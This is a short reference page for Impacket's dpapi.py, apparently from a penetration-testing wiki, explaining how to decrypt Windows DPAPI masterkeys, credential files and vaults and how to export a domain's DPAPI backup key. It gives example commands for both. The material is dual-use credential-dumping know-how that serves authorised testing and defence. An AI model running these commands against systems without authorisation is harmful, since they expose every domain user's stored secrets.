---
authors: ShutdownRepo
category: impacket
---

# dpapi.py

[dpapi.py](https://github.com/fortra/impacket/blob/master/examples/dpapi.py) decrypts [DPAPI](https://www.thehacker.recipes/ad/movement/credentials/dumping/dpapi-protected-secrets)-protected secrets: masterkeys, Credential files, Vault credentials/policies and raw DATA_BLOBs. It can decrypt locally (with a masterkey, the user's SID+password, or the domain backup key) or ask the DC to decrypt a masterkey remotely.

## Commons

<!--@include: ./_auth-options.md-->

## Specificities

* `masterkey -file F -sid SID [-password P | -pvk BACKUP.pvk]`: decrypt a masterkey (locally with the user's password, or with the domain backup private key `-pvk`).
* `credential -file F -key KEY` / `vault`: decrypt a Credential file / Vault using a decrypted masterkey.
* `blob -file F -key KEY [-entropy E]`: decrypt an arbitrary DATA_BLOB.
* `backupkeys -t domain/user:pass@dc --export`: retrieve the domain DPAPI backup key (the master key to decrypt every user's secrets).

```bash
# Extract the domain backup key (Domain Admin)
dpapi.py backupkeys -t 'DOMAIN/administrator:password@dc01' --export
```

```bash
# Decrypt a masterkey with the backup key, then a credential
dpapi.py masterkey -file masterkeyfile -pvk backup.pvk
dpapi.py credential -file credfile -key '0x...'
```

> [!TIP]
> See [DPAPI on The Hacker Recipes](https://www.thehacker.recipes/ad/movement/credentials/dumping/dpapi-protected-secrets).
